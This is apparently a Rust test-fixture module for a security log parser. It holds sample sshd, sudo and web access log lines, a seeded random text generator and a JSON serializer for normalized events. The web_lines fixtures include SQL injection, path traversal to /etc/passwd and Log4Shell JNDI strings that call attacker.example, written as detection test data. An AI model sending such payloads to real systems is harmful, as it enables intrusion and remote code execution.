//! What every log parser suite reads: Node's fixtures (`LogParserFixtures.ts`), its seeded
//! generator (`SeededRandom.ts`, `GeneratedTexts.ts`) and an event as Node's JSON writes it.

#![allow(dead_code)]

use chrono::{DateTime, SecondsFormat, Utc};
use ou_security::log_parsers::access_log_format::read_access_log_format;
use ou_security::log_parsers::client_address_trust::{to_trusted_proxies, NetworkAddressBlock};
use ou_security::log_parsers::SecurityLogLine;
use ou_security::normalized_event::{NormalizedEvent, StoredTimeRange};
use serde_json::{json, Map, Value};

/// `LOG_TIME`.
pub fn log_time() -> DateTime<Utc> {
    DateTime::parse_from_rfc3339("2026-10-19T10:00:00.000Z")
        .map(|time| time.with_timezone(&Utc))
        .unwrap_or_default()
}

/// The log id `logLine` gives a line.
pub const LOG_ID: &str = "0192f1a0-0000-7000-8000-000000000001";

/// `logLine(body, attributes, logId)`.
pub fn log_line_with(body: &str, attributes: Value, log_id: &str) -> SecurityLogLine {
    SecurityLogLine {
        body: body.to_owned(),
        attributes: match attributes {
            Value::Object(map) => map,
            _ => Map::new(),
        },
        time: log_time(),
        log_id: Some(log_id.to_owned()),
        ..SecurityLogLine::default()
    }
}

/// `logLine(body, attributes)`.
pub fn log_line_attrs(body: &str, attributes: Value) -> SecurityLogLine {
    log_line_with(body, attributes, LOG_ID)
}

/// `logLine(body)`.
pub fn log_line(body: &str) -> SecurityLogLine {
    log_line_with(body, json!({}), LOG_ID)
}

/// sshd, as an auth log, the journal and syslog write it (`SSH_LINES`).
pub mod ssh_lines {
    pub const FAILED_PASSWORD_INVALID_USER: &str = "Oct 19 10:00:01 web-03 sshd[2210]: Failed password for invalid user admin from 203.0.113.7 port 52314 ssh2";
    pub const FAILED_PASSWORD_ROOT: &str =
        "Failed password for root from 198.51.100.23 port 41200 ssh2";
    pub const FAILED_PUBLIC_KEY_IPV6: &str =
        "sshd[77]: Failed publickey for git from 2001:db8::1 port 2222 ssh2: RSA SHA256:4vKlHy7Q";
    pub const INVALID_USER: &str = "Invalid user oracle from 203.0.113.8 port 60001";
    pub const ACCEPTED_PUBLIC_KEY: &str =
        "Accepted publickey for ubuntu from 198.51.100.4 port 51234 ssh2: ED25519 SHA256:p9cIzwJZ";
    pub const ACCEPTED_PASSWORD: &str =
        "Accepted password for alice from 192.0.2.10 port 50000 ssh2";
    pub const ACCEPTED_KEYBOARD_INTERACTIVE: &str =
        "Accepted keyboard-interactive/pam for bob from 192.0.2.11 port 50001 ssh2";
    pub const FAILED_NONE: &str = "Failed none for invalid user test from 203.0.113.9 port 1 ssh2";

    pub const ALL: [&str; 8] = [
        FAILED_PASSWORD_INVALID_USER,
        FAILED_PASSWORD_ROOT,
        FAILED_PUBLIC_KEY_IPV6,
        INVALID_USER,
        ACCEPTED_PUBLIC_KEY,
        ACCEPTED_PASSWORD,
        ACCEPTED_KEYBOARD_INTERACTIVE,
        FAILED_NONE,
    ];
}

/// Lines near an SSH sign-in that are not one (`NOT_SSH_SIGN_INS`).
pub const NOT_SSH_SIGN_INS: [&str; 8] = [
    "Failed to start nginx.service: Unit nginx.service not found.",
    "Failed password for root from not-an-address port 22 ssh2",
    "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.7  user=root",
    "Received disconnect from 203.0.113.7 port 52314:11: Bye Bye [preauth]",
    "Failed magic for root from 203.0.113.7 port 22 ssh2",
    "Connection closed by authenticating user root 203.0.113.7 port 39782 [preauth]",
    "Accepted the terms for the contract from legal",
    "",
];

/// sudo's lines (`SUDO_LINES`).
pub mod sudo_lines {
    pub const COMMAND_RUN: &str = "Oct 19 10:02:11 web-03 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow";
    pub const WRONG_PASSWORD: &str = "alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash";
    pub const NOT_IN_SUDOERS: &str =
        "bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/ls";
    pub const WITHOUT_TTY: &str = "carol : PWD=/srv ; USER=postgres ; COMMAND=/usr/bin/psql -l";

    pub const ALL: [&str; 4] = [COMMAND_RUN, WRONG_PASSWORD, NOT_IN_SUDOERS, WITHOUT_TTY];
}

/// `NOT_SUDO_LINES`.
pub const NOT_SUDO_LINES: [&str; 4] = [
    "COMMAND=/bin/ls",
    "nothing here ; COMMAND=/bin/ls",
    "two words : TTY=pts/0 ; COMMAND=",
    "pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)",
];

/// `WEB_LINES`.
pub mod web_lines {
    pub const SQL_INJECTION_ENCODED: &str = r#"203.0.113.40 - - [19/Oct/2026:10:00:00 +0000] "GET /item?id=1%27%20or%201%3D1 HTTP/1.1" 200 512 "-" "sqlmap/1.7.2#stable""#;
    pub const PATH_TRAVERSAL: &str = r#"203.0.113.41 - - [19/Oct/2026:10:00:05 +0000] "GET /static/../../etc/passwd HTTP/1.1" 404 153 "-" "curl/8.5.0""#;
    pub const LOG4SHELL_IN_USER_AGENT: &str = r#"203.0.113.42 - - [19/Oct/2026:10:00:09 +0000] "GET / HTTP/1.1" 200 612 "-" "${jndi:ldap://attacker.example/a}""#;
    pub const JSON_ACCESS_LOG: &str = r#"{"remote_addr":"203.0.113.43","request":"GET /search?q=1 union select password from users HTTP/1.1","status":"200","http_user_agent":"python-requests/2.32"}"#;
    pub const LOG4SHELL_IN_APPLICATION_LOG: &str = "WARN rejected header X-Api-Version=${jndi:ldap://attacker.example/x} from 203.0.113.44 on /api/v1/orders";
}

/// A Hash rule's token of today's form, and one made before tokens were keyed.
pub const KEYED_TOKEN: &str = "[HASHED:3f9a1c0e7b2d4a68]";
pub const LEGACY_TOKEN: &str = "[HASHED:8c87b489]";
/// `IPV4_ADDRESS_MASK`, `IPV6_ADDRESS_MASK`.
pub const IPV4_ADDRESS_MASK: &str = "***.***.***.***";
pub const IPV6_ADDRESS_MASK: &str = "****:****:****:****:****:****:****:****";

/// `seededRandom(seed)`: mulberry32, as every Node suite draws its numbers.
pub struct SeededRandom {
    state: u32,
}

impl SeededRandom {
    pub fn new(seed: u64) -> Self {
        Self { state: seed as u32 }
    }

    /// `random()`: a fraction from 0 up to 1.
    pub fn fraction(&mut self) -> f64 {
        self.state = self.state.wrapping_add(0x6d2b_79f5);
        let state = self.state;
        let mut mixed = (state ^ (state >> 15)).wrapping_mul(state | 1);
        mixed ^= mixed.wrapping_add((mixed ^ (mixed >> 7)).wrapping_mul(mixed | 61));

        f64::from(mixed ^ (mixed >> 14)) / 4_294_967_296.0
    }

    /// `random(limit)`: a whole number from 0 up to `limit`.
    pub fn below(&mut self, limit: usize) -> usize {
        (self.fraction() * limit as f64).floor() as usize
    }
}

/// `generatedTexts(count, seed, alphabet, longest)`.
pub fn generated_texts(count: usize, seed: u64, alphabet: &[&str], longest: usize) -> Vec<String> {
    let mut random = SeededRandom::new(seed);
    let mut texts = Vec::with_capacity(count);

    for _ in 0..count {
        let length = random.below(longest + 1);
        let mut text = String::new();

        for _ in 0..length {
            text.push_str(alphabet[random.below(alphabet.len())]);
        }

        texts.push(text);
    }

    texts
}

fn iso(time: &DateTime<Utc>) -> String {
    time.to_rfc3339_opts(SecondsFormat::Millis, true)
}

/// An event as Node's `JSON.stringify` writes it: the keys it sets, in camelCase.
pub fn node_json(event: &NormalizedEvent) -> Value {
    let mut object = Map::new();
    object.insert("time".into(), json!(iso(&event.time)));
    object.insert("eventUid".into(), json!(event.event_uid));

    if !event.event_uid_aliases.is_empty() {
        object.insert("eventUidAliases".into(), json!(event.event_uid_aliases));
    }

    match &event.stored_time_range {
        StoredTimeRange::Undefined => {}
        StoredTimeRange::Anywhere => {
            object.insert("storedTimeRange".into(), Value::Null);
        }
        StoredTimeRange::Between {
            start_time,
            end_time,
        } => {
            object.insert(
                "storedTimeRange".into(),
                json!({ "startTime": iso(start_time), "endTime": iso(end_time) }),
            );
        }
    }

    for (key, value) in [
        ("categoryUid", json!(event.category_uid)),
        ("categoryName", json!(event.category_name)),
        ("classUid", json!(event.class_uid)),
        ("className", json!(event.class_name)),
        ("activityName", json!(event.activity_name)),
        ("severityId", json!(event.severity_id)),
        ("severityName", json!(event.severity_name)),
        ("statusName", json!(event.status_name)),
        ("message", json!(event.message)),
        ("vendorName", json!(event.vendor_name)),
        ("productName", json!(event.product_name)),
        ("ruleId", json!(event.rule_id)),
        ("ruleName", json!(event.rule_name)),
        ("mitreTactics", json!(event.mitre_tactics)),
        ("mitreTechniques", json!(event.mitre_techniques)),
        ("principalUser", json!(event.principal_user)),
        ("principalHost", json!(event.principal_host)),
        ("principalIp", json!(event.principal_ip)),
        ("principalProcess", json!(event.principal_process)),
        ("processName", json!(event.process_name)),
        ("processPath", json!(event.process_path)),
        ("processCommandLine", json!(event.process_command_line)),
        ("parentProcessName", json!(event.parent_process_name)),
        ("parentProcessPath", json!(event.parent_process_path)),
        (
            "parentProcessCommandLine",
            json!(event.parent_process_command_line),
        ),
        ("targetUser", json!(event.target_user)),
        ("targetHost", json!(event.target_host)),
        ("targetIp", json!(event.target_ip)),
        ("targetPort", json!(event.target_port)),
        ("targetResource", json!(event.target_resource)),
        ("observables", json!(event.observables)),
        ("attributes", Value::Object(event.attributes.clone())),
    ] {
        object.insert(key.into(), value);
    }

    for (key, value) in [
        ("traceId", &event.trace_id),
        ("spanId", &event.span_id),
        ("sessionId", &event.session_id),
        ("requestOutcome", &event.request_outcome),
    ] {
        if let Some(value) = value {
            object.insert(key.into(), json!(value));
        }
    }

    Value::Object(object)
}

/// A corpus case's line, as the oracle's generator wrote it.
pub fn line_of_spec(spec: &Value) -> SecurityLogLine {
    let text = |key: &str| spec.get(key).and_then(Value::as_str).map(str::to_owned);
    let mut line = SecurityLogLine {
        body: text("body").unwrap_or_default(),
        attributes: spec
            .get("attributes")
            .and_then(Value::as_object)
            .cloned()
            .unwrap_or_default(),
        time: text("time")
            .and_then(|time| DateTime::parse_from_rfc3339(&time).ok())
            .map(|time| time.with_timezone(&Utc))
            .unwrap_or_else(log_time),
        log_id: text("logId").filter(|id| !id.is_empty()),
        service_name: text("serviceName"),
        resource_id: text("resourceId"),
        resource_type: text("resourceType"),
        trace_id: text("traceId"),
        span_id: text("spanId"),
        session_id: text("sessionId"),
        trusted_proxies: None,
    };

    let proxies_text = text("trustedProxiesText");
    let trusts_private = spec.get("trustsPrivateAddresses").and_then(Value::as_bool);
    let reads_forwarded_for = spec
        .get("readsAccessLogForwardedFor")
        .and_then(Value::as_bool);
    let blocks = |key: &str| -> Option<Vec<NetworkAddressBlock>> {
        spec.get(key).and_then(Value::as_array).map(|items| {
            items
                .iter()
                .filter_map(Value::as_str)
                .filter_map(NetworkAddressBlock::parse)
                .collect()
        })
    };
    let proxy_blocks = blocks("proxyBlocks");
    let untrusted_blocks = blocks("untrustedBlocks");
    let format_text = text("accessLogFormatText");

    if proxies_text.is_some()
        || trusts_private.is_some()
        || reads_forwarded_for.is_some()
        || proxy_blocks.is_some()
        || format_text.is_some()
    {
        let mut proxies = to_trusted_proxies(proxies_text.as_deref().unwrap_or(""));
        proxies.trusts_private_addresses = trusts_private;
        proxies.reads_access_log_forwarded_for = reads_forwarded_for;

        if let Some(blocks) = proxy_blocks {
            proxies.blocks = blocks;
        }

        proxies.untrusted_blocks = untrusted_blocks.unwrap_or_default();
        proxies.access_log_format =
            format_text.and_then(|text| read_access_log_format(&text).ok().flatten());
        line.trusted_proxies = Some(proxies);
    }

    line
}
